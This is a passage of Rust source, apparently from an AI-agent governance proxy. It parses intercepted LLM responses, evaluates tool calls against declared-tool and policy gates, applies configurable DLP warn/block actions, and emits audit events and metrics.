//! Generic body-parser + Gate-1/2/3 orchestration.
//!
//! Parameterised on `C: MitmContext` so both the cloud gateway and the
//! endpoint shield proxy can call the same body-parsing pipeline.
//!
//! Gate-2 (Cedar policy on cloud, local PDP on endpoint) is injected via
//! a closure parameter — the trait cannot carry it because Cedar is a
//! cloud-only dependency.

use std::future::Future;

use agentum_audit_endpoint::endpoint::{
    self as audit_endpoint, AuditEvent as EndpointAuditEvent, EventKind, PromptRetention,
    RedactedMessage,
};
use agentum_core::tier_limits::PromptCaptureMode;
use agentum_llm_filter::{self, EvalContext, LlmProvider};
use once_cell::sync::Lazy;

use crate::{
    EnforcementPosture, GatewayMode, MitmContext, ShellCallAudit, ToolCallDecisionEvent,
    ToolCallObserved, OBSERVE_WOULD_DENY_PREFIX,
};

/// GOVERNED-CAPABILITY-LIFECYCLE Phase A.3 (GAP 1) — make the per-agent
/// governance posture authoritative over the global proxy mode on the STRIP
/// path. The strip/block guards used to gate on the GLOBAL `GatewayMode` alone
/// (`mode == Enforce`), so a per-agent `enforce` posture would not block under
/// a shared PDP running in global `observe`. This collapses the two signals
/// into one boolean:
///
/// * `Enforce` posture → `true`  — this agent ALWAYS strips its denied tools,
///   regardless of the global mode.
/// * `Observe` posture → `false` — this agent NEVER strips (learning mode: log
///   the would-deny only, even under global `enforce`).
/// * `Inherit` / NULL posture → follow the global mode (`mode == Enforce`).
///   This is byte-for-byte the legacy behavior.
fn effective_enforce(posture: agentum_llm_filter::GovernancePosture, mode: GatewayMode) -> bool {
    use agentum_llm_filter::GovernancePosture;
    match posture {
        GovernancePosture::Enforce => true,
        GovernancePosture::Observe => false,
        GovernancePosture::Inherit => mode == GatewayMode::Enforce,
    }
}

/// R01 §4: `true` when `ctx` reports the endpoint Observe (audit-only)
/// posture. The cloud gateway / MCP adapter / PDP proxy report no posture, so
/// this is `false` for them and every branch it gates is dead code there.
fn is_observe<C: MitmContext>(ctx: &C) -> bool {
    ctx.enforcement_posture() == Some(EnforcementPosture::Observe)
}

/// R01 §4: classify a request-side DLP finding whose action-table verdict is
/// `action`. Returns `(fold_into_outcome, would_block)`:
///
/// - `Block` under Enforce / no posture ⇒ `(true, false)` — the caller's
///   `DlpOutcome::Block` short-circuits the request exactly as before.
/// - `Block` under the endpoint Observe posture ⇒ `(false, true)` — downgraded
///   to a warn: the request is forwarded unmodified (no 403, no redaction) and
///   the finding's decision audit carries `would_block = true`.
/// - `Warn` ⇒ `(false, false)`.
fn dlp_block_disposition<C: MitmContext>(ctx: &C, action: DlpSeverityAction) -> (bool, bool) {
    if action != DlpSeverityAction::Block {
        return (false, false);
    }
    if is_observe(ctx) {
        (false, true)
    } else {
        (true, false)
    }
}

/// R01 §4: audit bag for a request-side DLP finding's decision event — the
/// posture label on every finding the endpoint audits, plus the would-deny
/// reason when the finding was downgraded from a block. `None` for hosts with
/// no posture concept (cloud gateway, uprobe, tests) so their events are
/// byte-for-byte unchanged.
fn dlp_finding_audit<C: MitmContext>(
    ctx: &C,
    would_block: bool,
    reason: &str,
) -> Option<ShellCallAudit> {
    let posture = ctx.enforcement_posture()?;
    Some(
        ShellCallAudit::default()
            .with_posture(Some(posture.as_str()))
            .with_would_deny_reason(would_block.then(|| format!("dlp block: {reason}"))),
    )
}

/// R01 §4: the `would_deny_reason` of an observe-softened decision — its
/// `reason` with [`OBSERVE_WOULD_DENY_PREFIX`] stripped (the first deny reason
/// the call would have received).
fn would_deny_reason_of(reason: Option<&str>) -> String {
    let r = reason.unwrap_or("").trim();
    let r = r.strip_prefix(OBSERVE_WOULD_DENY_PREFIX).unwrap_or(r);
    if r.is_empty() {
        "unspecified".to_string()
    } else {
        r.to_string()
    }
}

/// eP1f — gated out-param slot for streaming token usage. `Some((prompt,
/// completion))` once both counts are accumulated; `None` until then. Boxed in
/// an `Arc<Mutex<…>>` so the spawned SSE-filter task and the outer scope can
/// share it; the outer scope reads it AFTER the filter task exits.
pub type StreamingUsageSlot = std::sync::Arc<std::sync::Mutex<Option<(u64, u64)>>>;

/// Process-wide DLP detector (built-in classifier set).
///
/// Construction compiles ~14 regexes and allocates per-classifier state
/// (~100 µs the first time). After that the detector is shared read-only
/// across every MITM body-parse, so hot-path scans pay only the per-byte
/// regex cost. We keep it here (rather than behind a 9th `MitmContext`
/// trait method) so that every impl gets identical DLP behaviour for
/// free and the trait surface stays at its 8-method cap.
static DLP_DETECTOR: Lazy<std::sync::RwLock<std::sync::Arc<agentum_dlp::Detector>>> =
    Lazy::new(|| {
        std::sync::RwLock::new(std::sync::Arc::new(
            agentum_dlp::Detector::default_builtins(),
        ))
    });

/// Snapshot the ACTIVE detector. Returns a cheap `Arc` clone so the read lock is
/// released before the (potentially long) scan runs — never hold the lock across
/// a scan, and never across an await.
///
/// A poisoned lock degrades to the last-known detector rather than failing the
/// request: DLP must keep scanning even if some other thread panicked.
/// DLP-2 — per-scope detectors for a host that multiplexes tenants in ONE
/// process, keyed by the resolved DLP scope value.
///
/// Empty (the default) means every request uses [`DLP_DETECTOR`], which is the
/// exact pre-DLP-2 behaviour. The cloud gateway and endpoint shield-proxy
/// never populate this.
static DLP_DETECTORS_BY_SCOPE: Lazy<
    std::sync::RwLock<std::collections::HashMap<String, std::sync::Arc<agentum_dlp::Detector>>>,
> = Lazy::new(|| std::sync::RwLock::new(std::collections::HashMap::new()));

/// DLP-2 — snapshot the detector for `scope`, falling back to the
/// process-wide one.
///
/// WHY THIS EXISTS: the process detector is built by UNIONING every scope's
/// operator-authored patterns, so on a shared gateway tenant A's custom regex
/// matched tenant B's traffic — B's content could be masked or blocked by a rule
/// B never configured. A per-scope detector keeps one tenant's patterns off
/// another tenant's data.
///
/// Falls back (rather than denying) when a scope has no entry: a missing DLP
/// detector means FEWER detections, so failing closed here is not available —
/// the agent-level detector is the safest available baseline. Operators who need
/// hard per-tenant isolation get it by configuring every scope.
pub(crate) fn dlp_detector_for(scope: Option<&str>) -> std::sync::Arc<agentum_dlp::Detector> {
    if let Some(scope) = scope {
        let found = match DLP_DETECTORS_BY_SCOPE.read() {
            Ok(g) => g.get(scope).cloned(),
            Err(poisoned) => poisoned.into_inner().get(scope).cloned(),
        };
        if let Some(d) = found {
            return d;
        }
    }
    dlp_detector()
}

/// DLP-2 — install (replacing) the per-scope detector set. Called by the PDP
/// after each bundle load, alongside [`install_dlp_detector`]. An empty map
/// restores the single-detector behaviour, so removing all per-scope DLP config
/// takes effect.
pub fn install_dlp_detectors_by_scope(
    detectors: std::collections::HashMap<String, agentum_dlp::Detector>,
) {
    let next: std::collections::HashMap<String, std::sync::Arc<agentum_dlp::Detector>> = detectors
        .into_iter()
        .map(|(k, v)| (k, std::sync::Arc::new(v)))
        .collect();
    match DLP_DETECTORS_BY_SCOPE.write() {
        Ok(mut g) => *g = next,
        Err(poisoned) => *poisoned.into_inner() = next,
    }
}

fn dlp_detector() -> std::sync::Arc<agentum_dlp::Detector> {
    match DLP_DETECTOR.read() {
        Ok(g) => std::sync::Arc::clone(&g),
        Err(poisoned) => std::sync::Arc::clone(&poisoned.into_inner()),
    }
}

/// DLP-1 — install a detector compiled from operator-authored patterns
/// (bundle `dlp.custom_regex[]`), replacing the builtins-only default.
///
/// Called by the PDP after each bundle load, so operator patterns take effect
/// without a restart. Safe to call repeatedly; the last install wins. Idempotent
/// and lock-scoped: the write guard is dropped before returning.
///
/// WHY A PROCESS-GLOBAL IS CORRECT HERE: an R22/PDP sidecar serves exactly ONE
/// agent (`AGENTUM_AGENT_ID`), so "the active bundle's patterns" is a
/// process-wide fact. Hosts that serve many tenants in one process (the cloud
/// gateway) simply never call this and keep the builtins.
/// DLP-1 test hook — scan `text` with the ACTIVE process detector and return
/// the serde tags of the kinds found. Exists so downstream crates can assert that
/// an installed detector is really the one the filter consults, without exposing
/// the detector itself.
/// DLP-2 test hook — scan with the detector that would serve `scope`, so
/// downstream crates can assert per-tenant ISOLATION (that tenant A's pattern does
/// NOT fire on tenant B's traffic) without exposing the detectors themselves.
pub fn dlp_scan_for_test_scoped(text: &str, scope: Option<&str>) -> Vec<String> {
    dlp_detector_for(scope)
        .scan(text)
        .findings
        .into_iter()
        .map(|f| f.kind.redact_tag().to_ascii_lowercase())
        .collect()
}

pub fn dlp_scan_for_test(text: &str) -> Vec<String> {
    dlp_detector()
        .scan(text)
        .findings
        .into_iter()
        .map(|f| f.kind.redact_tag().to_ascii_lowercase())
        .collect()
}

pub fn install_dlp_detector(detector: agentum_dlp::Detector) {
    let next = std::sync::Arc::new(detector);
    match DLP_DETECTOR.write() {
        Ok(mut g) => *g = next,
        // Poisoned: clear the poison by overwriting the value anyway.
        Err(poisoned) => *poisoned.into_inner() = next,
    }
}

// ── Operator-configurable DLP enforcement ───────────────────────────────
//
// `scan_request_prompts` / `scan_request_tool_results` /
// `scan_request_tool_call_arguments` are OBSERVE-ONLY scanners — they emit
// audit events but never signal a block decision. A per-severity
// operator-configurable action table lets regulated tenants escalate
// critical-class PII findings to a block without writing a Cedar rule per
// classifier. The signal is carried back to callers via [`DlpOutcome`];
// whether that signal actually short-circuits the request is the caller's
// decision, and is suppressed entirely when the gateway runs in
// [`GatewayMode::Observe`].
//
// Coexists with Cedar rules on tool arguments (`context.arguments`,
// `context.arguments_text`); DLP severity-based enforcement is the blanket
// policy dial.

/// Per-severity enforcement action. `Warn` preserves the audit-only default;
/// `Block` escalates a finding at or above the given severity
/// into a [`DlpOutcome::Block`] that the caller can honor by short-circuiting
/// the request.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum DlpSeverityAction {
    Warn,
    Block,
}

/// Action table keyed by severity. Process-wide — per-tenant policy is a
/// future enhancement (needs per-tenant config delivery, same deferral as
/// the severity threshold).
#[derive(Debug, Clone, Copy)]
pub struct DlpActionTable {
    pub low: DlpSeverityAction,
    pub medium: DlpSeverityAction,
    pub high: DlpSeverityAction,
    pub critical: DlpSeverityAction,
}

impl DlpActionTable {
    /// Look up the action for a given finding severity.
    pub fn action_for(&self, s: agentum_dlp::Severity) -> DlpSeverityAction {
        use agentum_dlp::Severity;
        match s {
            Severity::Low => self.low,
            Severity::Medium => self.medium,
            Severity::High => self.high,
            Severity::Critical => self.critical,
        }
    }

    /// Default is "warn everywhere" — the signal + config, not
    /// a behavioral change. Operators opt into block via env vars.
    pub const fn warn_all() -> Self {
        Self {
            low: DlpSeverityAction::Warn,
            medium: DlpSeverityAction::Warn,
            high: DlpSeverityAction::Warn,
            critical: DlpSeverityAction::Warn,
        }
    }
}

const DLP_ACTION_ENV_LOW: &str = "AGENTUM_DLP_ACTION_LOW";
const DLP_ACTION_ENV_MEDIUM: &str = "AGENTUM_DLP_ACTION_MEDIUM";
const DLP_ACTION_ENV_HIGH: &str = "AGENTUM_DLP_ACTION_HIGH";
const DLP_ACTION_ENV_CRITICAL: &str = "AGENTUM_DLP_ACTION_CRITICAL";

fn parse_dlp_action(env_name: &str, default_action: DlpSeverityAction) -> DlpSeverityAction {
    match std::env::var(env_name)
        .unwrap_or_default()
        .to_ascii_lowercase()
        .as_str()
    {
        "block" => DlpSeverityAction::Block,
        "warn" => DlpSeverityAction::Warn,
        // Empty or unrecognized → fall back to the safe default for this severity.
        _ => default_action,
    }
}

/// Process-wide action table loaded once on first scan. Env vars:
/// - `AGENTUM_DLP_ACTION_CRITICAL = warn | block` (default `block`)
/// - `AGENTUM_DLP_ACTION_HIGH     = warn | block` (default `block`)
/// - `AGENTUM_DLP_ACTION_MEDIUM   = warn | block` (default `warn`)
/// - `AGENTUM_DLP_ACTION_LOW      = warn | block` (default `warn`)
///
/// Defaults are safe-by-default (block at high/critical).
/// Operators wanting the audit-only posture must set
/// `AGENTUM_DLP_ACTION_HIGH=warn` and `AGENTUM_DLP_ACTION_CRITICAL=warn`.
pub static DLP_ACTION_TABLE: Lazy<DlpActionTable> = Lazy::new(|| DlpActionTable {
    low: parse_dlp_action(DLP_ACTION_ENV_LOW, DlpSeverityAction::Warn),
    medium: parse_dlp_action(DLP_ACTION_ENV_MEDIUM, DlpSeverityAction::Warn),
    high: parse_dlp_action(DLP_ACTION_ENV_HIGH, DlpSeverityAction::Block),
    critical: parse_dlp_action(DLP_ACTION_ENV_CRITICAL, DlpSeverityAction::Block),
});

/// Outcome of a DLP scan on a request body.
///
/// Returned by `scan_request_prompts`, `scan_request_tool_results`, and
/// `scan_request_tool_call_arguments`. Every finding emits an audit event
/// regardless of this outcome; the outcome tells the caller whether the
/// policy asks them to short-circuit the request.
///
/// The outcome is INDEPENDENT of [`GatewayMode`]. Under `Observe`, callers
/// ignore `Block`. Under `Enforce`, callers should short-circuit.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum DlpOutcome {
    /// No finding met the block threshold. Request should proceed.
    Pass,
    /// At least one finding met the block threshold. Under `Enforce`
    /// the caller should short-circuit; under `Observe` the signal is
    /// advisory and the request still proceeds.
    Block {
        /// Highest severity that triggered a block (for dashboard grouping).
        severity: agentum_dlp::Severity,
        /// PII kind tags that triggered (sorted, deduplicated).
        kinds: Vec<String>,
        /// Human-readable surface identifier — e.g.
        /// `"dlp:prompt:user:3"` or `"dlp:tool_call_args:bash"`. Callers
        /// include this in the 403 body / audit reason they surface.
        reason: String,
    },
}

impl DlpOutcome {
    /// True iff this outcome asks the caller to short-circuit.
    pub fn should_block(&self) -> bool {
        matches!(self, DlpOutcome::Block { .. })
    }
}

/// Helper: fold a new (severity, kinds, reason) finding into the
/// running worst-block outcome. Keeps the highest severity seen.
fn fold_block_outcome(
    current: DlpOutcome,
    severity: agentum_dlp::Severity,
    kinds: &[&'static str],
    reason: String,
) -> DlpOutcome {
    let should_replace = match &current {
        DlpOutcome::Pass => true,
        DlpOutcome::Block {
            severity: curr_sev, ..
        } => severity > *curr_sev,
    };
    if should_replace {
        DlpOutcome::Block {
            severity,
            kinds: kinds.iter().map(|k| (*k).to_string()).collect(),
            reason,
        }
    } else {
        current
    }
}

/// Filter tool calls from a non-streaming LLM response body.
///
/// Parses the JSON response body, evaluates each tool call through the
/// Gate-1 (declared_tools) + Gate-2 (policy closure) pipeline, emits audit events via `MitmContext`, and
/// optionally rewrites the response to strip blocked tool calls.
///
/// Returns `true` if the response was rewritten (caller should NOT write
/// the original bytes). Returns `false` if the response should be
/// forwarded unchanged.
///
/// # Parameters
///
/// - `provider`: detected LLM provider (OpenAI / Anthropic).
/// - `body_slice`: raw response body bytes (after headers).
/// - `headers_bytes`: raw response header bytes (for Content-Length rewrite).
/// - `client`: writable stream to send the rewritten response to.
/// - `agent_id`, `session_id`, `tenant_id`: identity context.
/// - `declared_tools`: Gate-1 allowlist from the enforcer decision.
/// - `trust_level`: agent trust level string.
/// - `ctx`: the `MitmContext` impl (provides mode, audit emitters).
/// - `host`: upstream hostname (for audit events).
/// - `policy_check`: async closure `(agent_id, action, tenant_id, arguments_json) -> verdict`
///   for Gate-2 policy evaluation.
// reason: the MITM body-filter API is called from both the cloud gateway and
// the endpoint shield-proxy; each parameter is a distinct identity / wire field.
// Bundling into a struct would force every caller to reconstruct the struct on
// every per-request call without simplifying anything.
#[allow(clippy::too_many_arguments)]
pub async fn filter_non_streaming_body<C, W, F, Fut>(
    provider: LlmProvider,
    body_slice: &[u8],
    headers_bytes: &[u8],
    client: &mut W,
    agent_id: &str,
    session_id: &str,
    tenant_id: &str,
    declared_tools: &[String],
    trust_level: &str,
    ctx: &C,
    host: &str,
    policy_check: F,
    // eP1d-nonstream: optional masked `tool_sequence` out-param for the
    // governed-turn behavior dataset, mirroring the streaming `tool_sequence_out`
    // on `filter_sse_stream`. When `Some`, the wrapper — AFTER evaluation — builds
    // the ordered, DLP-masked tool-call sequence from the REAL Gate-1/2/3
    // decisions (correct `allowed`/`reason`, including `allowed=false` for blocked
    // tools) and stores it in the slot. Callers that want behavior analytics (the
    // PDP R22 proxy, gated on `behavior_analytics`) pass `Some`; all other callers
    // (the H2 path, gateway, shield-proxy) pass `None`, preserving prior behaviour
    // exactly (the slot is never written, and no masking work runs).
    #[allow(clippy::type_complexity)] tool_sequence_out: Option<
        std::sync::Arc<std::sync::Mutex<Option<serde_json::Value>>>,
    >,
) -> Result<bool, std::io::Error>
where
    C: MitmContext,
    W: tokio::io::AsyncWrite + Unpin,
    F: Fn(&str, &str, &str, &str) -> Fut,
    Fut: Future<Output = agentum_llm_filter::ToolCallVerdict>,
{
    // Thin transport wrapper over the transport-agnostic evaluator. The
    // evaluation (parse → emit observed → Gate-1/2/3 → emit decisions →
    // rewrite) is byte-identical to the pre-GR-03 inline logic; only the
    // HTTP/1.1 write moved here so the H2 path can reuse the evaluator.
    // H9: an upstream `Transfer-Encoding: chunked` and/or `Content-Encoding`
    // body must be decoded before evaluation — otherwise the JSON parse fails
    // and the response is forwarded ungoverned. On a rewrite the head is
    // rebuilt without those headers; on no rewrite the caller forwards the
    // ORIGINAL bytes, so the decoded copy never reaches the client.
    let decoded_body = decode_response_body(headers_bytes, body_slice);
    let eval_body: &[u8] = decoded_body.as_deref().unwrap_or(body_slice);
    let (rewritten, decisions) = evaluate_non_streaming_body(
        provider,
        eval_body,
        agent_id,
        session_id,
        tenant_id,
        declared_tools,
        trust_level,
        ctx,
        host,
        policy_check,
    )
    .await;

    // eP1d-nonstream: when the caller wants the behavior dataset, build the
    // masked `tool_sequence` from the SAME decisions the audit emits above used.
    // Args are DLP-masked inside `build_tool_sequence` so raw tool arguments
    // never leave this crate. Blocked tools carry `allowed=false` + their deny
    // `reason`, matching the streaming shape. Only runs when the slot is `Some`
    // (gated upstream on `behavior_analytics`); `None` is byte-for-byte today.
    if let Some(slot) = tool_sequence_out {
        if !decisions.is_empty() {
            let seq = build_tool_sequence(
                ctx.dlp_scope(),
                decisions.iter().map(|d| {
                    (
                        d.tool_call.id.as_str(),
                        d.tool_call.name.as_str(),
                        d.tool_call.arguments.as_str(),
                        d.allowed,
                        d.would_block,
                        d.reason.as_deref(),
                    )
                }),
            );
            if let Ok(mut guard) = slot.lock() {
                *guard = Some(seq);
            }
        }
    }

    match rewritten {
        Some(new_body) => {
            // H9: rebuild the head so Content-Length == bytes written and no
            // stale Transfer-Encoding / Content-Encoding survives (the
            // rewritten body is plain, un-chunked, uncompressed JSON).
            let new_head = rewrite_response_head(headers_bytes, new_body.len());
            client.write_all(&new_head).await?;
            client.write_all(&new_body).await?;
            Ok(true)
        }
        None => Ok(false),
    }
}

/// Gate-1/2/3 evaluation + audit emission for a fully-buffered LLM response
/// body. Transport-agnostic (GR-03): returns
/// `(Some(rewritten_body), decisions)` when Enforce-mode blocking rewrote the
/// body, `(None, decisions)` otherwise. The H1 wrapper
/// (`filter_non_streaming_body`) writes the body result over an HTTP/1.1 socket;
/// the H2 path (`mitm_h2::proxy_one_stream`) sends it as a single DATA frame.
///
/// eP1d-nonstream: the second tuple element carries the REAL per-tool Gate-1/2/3
/// decisions (`allowed` + `reason`) — the SAME vector that drove the audit emits
/// above. The H1 wrapper uses it to build the behavior-dataset `tool_sequence`
/// with the correct `allowed=false`/`reason` for blocked tools, instead of
/// re-parsing the (possibly rewritten) body with a hardcoded `allowed=true`.
/// When there are no tool calls (or the body doesn't parse) the vector is empty.
#[allow(clippy::too_many_arguments)]
pub async fn evaluate_non_streaming_body<C, F, Fut>(
    provider: LlmProvider,
    body_slice: &[u8],
    agent_id: &str,
    session_id: &str,
    tenant_id: &str,
    declared_tools: &[String],
    trust_level: &str,
    ctx: &C,
    host: &str,
    policy_check: F,
) -> (Option<Vec<u8>>, Vec<agentum_llm_filter::ToolCallDecision>)
where
    C: MitmContext,
    F: Fn(&str, &str, &str, &str) -> Fut,
    Fut: Future<Output = agentum_llm_filter::ToolCallVerdict>,
{
    let body_str = match std::str::from_utf8(body_slice) {
        Ok(s) => s,
        Err(_) => return (None, Vec::new()),
    };
    let mut body_json: serde_json::Value = match serde_json::from_str(body_str) {
        Ok(v) => v,
        Err(_) => return (None, Vec::new()),
    };

    let parsed = match agentum_llm_filter::parse_response(provider, &body_json) {
        Some(p) => p,
        None => return (None, Vec::new()),
    };

    if parsed.tool_calls.is_empty() {
        return (None, Vec::new());
    }

    // Emit tool-call-observed for every tool call.
    for tc in &parsed.tool_calls {
        let arg_bytes = tc.arguments.as_bytes();
        let arguments_hash = agentum_audit_endpoint::endpoint::event::hash_payload(arg_bytes);
        ctx.emit_tool_call_observed(&ToolCallObserved {
            tool_call_id: &tc.id,
            tool_name: &tc.name,
            arguments_hash,
            arguments_size_bytes: arg_bytes.len() as u32,
            provider: provider.as_str(),
            tenant_id: Some(tenant_id),
            device_id: None,
            agent_id: Some(agent_id),
            session_id: Some(session_id),
            host,
        });
    }

    // Gate 1 + 2: declared_tools check + policy closure.
    let eval_ctx = EvalContext {
        agent_id,
        session_id,
        tenant_id,
        declared_tools,
        trust_level,
        // GOVERNED-CAPABILITY-LIFECYCLE Phase A.2: read the agent's posture from
        // the deployment-specific MitmContext. The trait default is
        // `Inherit` (the EXACT legacy fence: empty declared = unconstrained,
        // non-empty blocks undeclared) so every impl that has NOT wired a real
        // posture — cloud gateway, shield-proxy endpoint, MCP adapter, the
        // capturing test ctxs — is byte-for-byte unchanged. Only the R22
        // `PdpMitmContext`, which sources the posture from the bundle's
        // `governance_posture`, returns `Observe` / `Enforce` here.
        posture: ctx.governance_posture(),
    };
    let decisions = agentum_llm_filter::evaluator::evaluate_tool_calls(
        &parsed.tool_calls,
        &eval_ctx,
        policy_check,
    )
    .await;

    // R23 §8.1: there is no Gate 3. A rule on tool-call arguments is a Cedar
    // rule on `context.arguments` / `context.arguments_text`, decided by the
    // Gate-2 `policy_check` above like every other rule.

    // Emit per-decision audit events (both Observe and Enforce).
    let mode = ctx.gateway_mode();
    let has_blocked = decisions.iter().any(|d| !d.allowed);
    for d in &decisions {
        let shell_audit = tool_call_audit(ctx, d);
        ctx.emit_tool_call_decision(&ToolCallDecisionEvent {
            tool_call_id: &d.tool_call.id,
            tool_name: &d.tool_call.name,
            allowed: d.allowed,
            // GOVERNED-CAPABILITY-LIFECYCLE Phase A.3 (GAP 2): persist the
            // observe-mode would-deny signal so an undeclared tool allowed by
            // learning mode is queryable (`would_block = true`).
            would_block: d.would_block,
            reason: d.reason.as_deref().unwrap_or(""),
            provider: provider.as_str(),
            streaming: false,
            mode,
            tenant_id: Some(tenant_id),
            device_id: None,
            agent_id: Some(agent_id),
            session_id: Some(session_id),
            host,
            // G2 — canonical MCP attribution resolved by the policy closure
            // (R22 MCP path); `None` for built-in / non-MCP tools.
            resource: d.resource.as_deref(),
            server_id: d.server_id.as_deref(),
            // Task B — every evaluated shell sub-action + redacted command.
            shell: shell_audit.as_ref(),
        });
        metrics::counter!(
            "agentum_llm_filter_tool_calls_total",
            "provider" => provider.as_str(),
            "outcome" => if d.allowed { "allowed" } else { "blocked" },
        )
        .increment(1);
    }

    // Rewrite only when the per-agent posture says to enforce. In Advisory mode
    // (or when nothing was blocked) the body is unchanged, but the REAL
    // `decisions` still flow back so the caller's behavior dataset records
    // `allowed=false` for tools that would have been blocked.
    //
    // GOVERNED-CAPABILITY-LIFECYCLE Phase A.3 (GAP 1): the strip is gated on
    // `effective_enforce`, which makes the per-agent posture authoritative over
    // the global mode. `Inherit`/NULL follows `mode == Enforce` (legacy), so an
    // agent that has not adopted the lifecycle is byte-for-byte unchanged.
    let effective_enforce = effective_enforce(ctx.governance_posture(), mode);
    if !effective_enforce || !has_blocked {
        return (None, decisions);
    }

    let rewritten = agentum_llm_filter::rewrite_response(provider, &mut body_json, &decisions)
        .map(|rewritten| rewritten.body);
    (rewritten, decisions)
}

// ─── ChunkedDecoder ─────────────────────────────────────────────────────────

/// Incremental HTTP/1.1 chunked transfer-encoding decoder.
///
/// Strips `<hex-size>\r\n` chunk headers and trailing `\r\n` after each
/// chunk body, yielding only the raw payload bytes. The terminal `0\r\n\r\n`
/// produces no output (caller detects it via the tail window and breaks).
struct ChunkedDecoder {
    buf: Vec<u8>,
    /// State machine:
    /// - `None`  → waiting for the next chunk-size line
    /// - `Some(n)` where n > 0 → reading n more body bytes
    /// - `Some(0)` → body done, waiting for the 2-byte CRLF trailer
    remaining: Option<usize>,
}

impl ChunkedDecoder {
    fn new() -> Self {
        Self {
            buf: Vec::with_capacity(4096),
            remaining: None,
        }
    }

    /// Feed raw upstream bytes (which may contain chunk framing). Returns
    /// the decoded payload bytes accumulated so far.
    fn feed(&mut self, data: &[u8]) -> Vec<u8> {
        self.buf.extend_from_slice(data);
        let mut out = Vec::new();

        loop {
            match self.remaining {
                None => {
                    // Looking for a chunk-size line "HEX\r\n"
                    if let Some(pos) = self.buf.windows(2).position(|w| w == b"\r\n") {
                        let size_str = std::str::from_utf8(&self.buf[..pos]).unwrap_or("").trim();
                        // Strip chunk extensions (";ext=val")
                        let size_hex = size_str.split(';').next().unwrap_or("").trim();
                        let size = usize::from_str_radix(size_hex, 16).unwrap_or(0);
                        self.buf.drain(..pos + 2); // consume "SIZE\r\n"
                        if size == 0 {
                            // Terminal chunk — drain the trailing "\r\n" if present.
                            if self.buf.starts_with(b"\r\n") {
                                self.buf.drain(..2);
                            }
                            break;
                        }
                        self.remaining = Some(size);
                    } else {
                        break; // need more data for the size line
                    }
                }
                Some(0) => {
                    // Body complete — consume the mandatory CRLF trailer.
                    if self.buf.len() >= 2 {
                        self.buf.drain(..2); // consume "\r\n"
                        self.remaining = None;
                    } else {
                        break; // need more data
                    }
                }
                Some(rem) => {
                    if self.buf.len() >= rem {
                        out.extend_from_slice(&self.buf[..rem]);
                        self.buf.drain(..rem);
                        // Transition to CRLF-trailer state instead of consuming
                        // immediately — the trailer bytes may arrive in the next read.
                        self.remaining = Some(0);
                    } else {
                        // Partial chunk body — take what we have, keep remainder.
                        out.extend_from_slice(&self.buf);
                        let taken = self.buf.len();
                        self.buf.clear();
                        self.remaining = Some(rem - taken);
                        break;
                    }
                }
            }
        }

        out
    }
}

/// Write `data` as a single HTTP/1.1 chunked transfer encoding chunk.
async fn write_chunk<W: tokio::io::AsyncWrite + Unpin>(
    writer: &mut W,
    data: &[u8],
) -> Result<(), std::io::Error> {
    use tokio::io::AsyncWriteExt;
    writer
        .write_all(format!("{:x}\r\n", data.len()).as_bytes())
        .await?;
    writer.write_all(data).await?;
    writer.write_all(b"\r\n").await
}

/// R01 §5: owns the streaming tracker and guarantees the decision audit is
/// emitted exactly once — explicitly via [`Self::emit_now`] on the normal path,
/// else from `Drop` (client disconnect, upstream error, dropped future).
struct StreamAuditGuard<'a, C: MitmContext> {
    ctx: &'a C,
    provider: LlmProvider,
    mode: GatewayMode,
    agent_id: &'a str,
    session_id: &'a str,
    tenant_id: &'a str,
    host: &'a str,
    tracker: agentum_llm_filter::StreamingToolCallTracker,
    emitted: bool,
}

impl<C: MitmContext> StreamAuditGuard<'_, C> {
    /// Emit the decision audit once; later calls (including `Drop`) no-op.
    fn emit_now(&mut self) {
        if self.emitted {
            return;
        }
        self.emitted = true;
        emit_stream_audit(
            self.ctx,
            self.provider,
            self.mode,
            self.agent_id,
            self.session_id,
            self.tenant_id,
            self.host,
            &self.tracker,
        );
    }
}

impl<C: MitmContext> Drop for StreamAuditGuard<'_, C> {
    fn drop(&mut self) {
        self.emit_now();
    }
}

/// Emit the audit for every decision a streaming tracker produced:
/// `ToolCallObserved` per completed call and one `DecisionEmitted` per
/// completed call. Emission shape mirrors the non-streaming path so
/// dashboards joining the two see identical fields. (R23 §8.1: Gate 3 is
/// retired, so there is no `ArgRedaction` to emit; an argument rule is a
/// Cedar deny, audited by its decision event.)
#[allow(clippy::too_many_arguments)]
fn emit_stream_audit<C: MitmContext>(
    ctx: &C,
    provider: LlmProvider,
    mode: GatewayMode,
    agent_id: &str,
    session_id: &str,
    tenant_id: &str,
    host: &str,
    tracker: &agentum_llm_filter::StreamingToolCallTracker,
) {
    // Emit ToolCallObserved for every completed streaming tool call —
    // mirror the non-streaming emit at the top of `evaluate_non_streaming_body`
    // so dashboards joining streaming + non-streaming events see the same
    // shape. Without this, providers that only stream (e.g. Claude Code)
    // produce zero `tool_call_observed` rows in ClickHouse even though
    // Gate-1/2/3 evaluation ran. Hash over the buffered arguments JSON;
    // same blake3 helper as the non-streaming path → identical hashes
    // for identical argument bodies.
    for d in &tracker.completed {
        let arg_bytes = d.tool_call.arguments.as_bytes();
        let arguments_hash = agentum_audit_endpoint::endpoint::event::hash_payload(arg_bytes);
        ctx.emit_tool_call_observed(&ToolCallObserved {
            tool_call_id: &d.tool_call.id,
            tool_name: &d.tool_call.name,
            arguments_hash,
            arguments_size_bytes: arg_bytes.len() as u32,
            provider: provider.as_str(),
            tenant_id: Some(tenant_id),
            device_id: None,
            agent_id: Some(agent_id),
            session_id: Some(session_id),
            host,
        });
    }

    // Emit per-decision audit events for completed streaming tool calls.
    for d in &tracker.completed {
        let shell_audit = tool_call_audit(ctx, d);
        ctx.emit_tool_call_decision(&ToolCallDecisionEvent {
            tool_call_id: &d.tool_call.id,
            tool_name: &d.tool_call.name,
            allowed: d.allowed,
            // GOVERNED-CAPABILITY-LIFECYCLE Phase A.3 (GAP 2): persist the
            // observe-mode would-deny signal on the streaming path too.
            would_block: d.would_block,
            reason: d.reason.as_deref().unwrap_or(""),
            provider: provider.as_str(),
            streaming: true,
            mode,
            tenant_id: Some(tenant_id),
            device_id: None,
            agent_id: Some(agent_id),
            session_id: Some(session_id),
            host,
            // G2 — canonical MCP attribution resolved by the streaming
            // cedar_check; `None` for built-in / non-MCP tools.
            resource: d.resource.as_deref(),
            server_id: d.server_id.as_deref(),
            // Task B — every evaluated shell sub-action + redacted command,
            // plus the R01 posture / would-deny / args visibility fields.
            shell: shell_audit.as_ref(),
        });
        metrics::counter!(
            "agentum_llm_filter_tool_calls_total",
            "provider" => provider.as_str(),
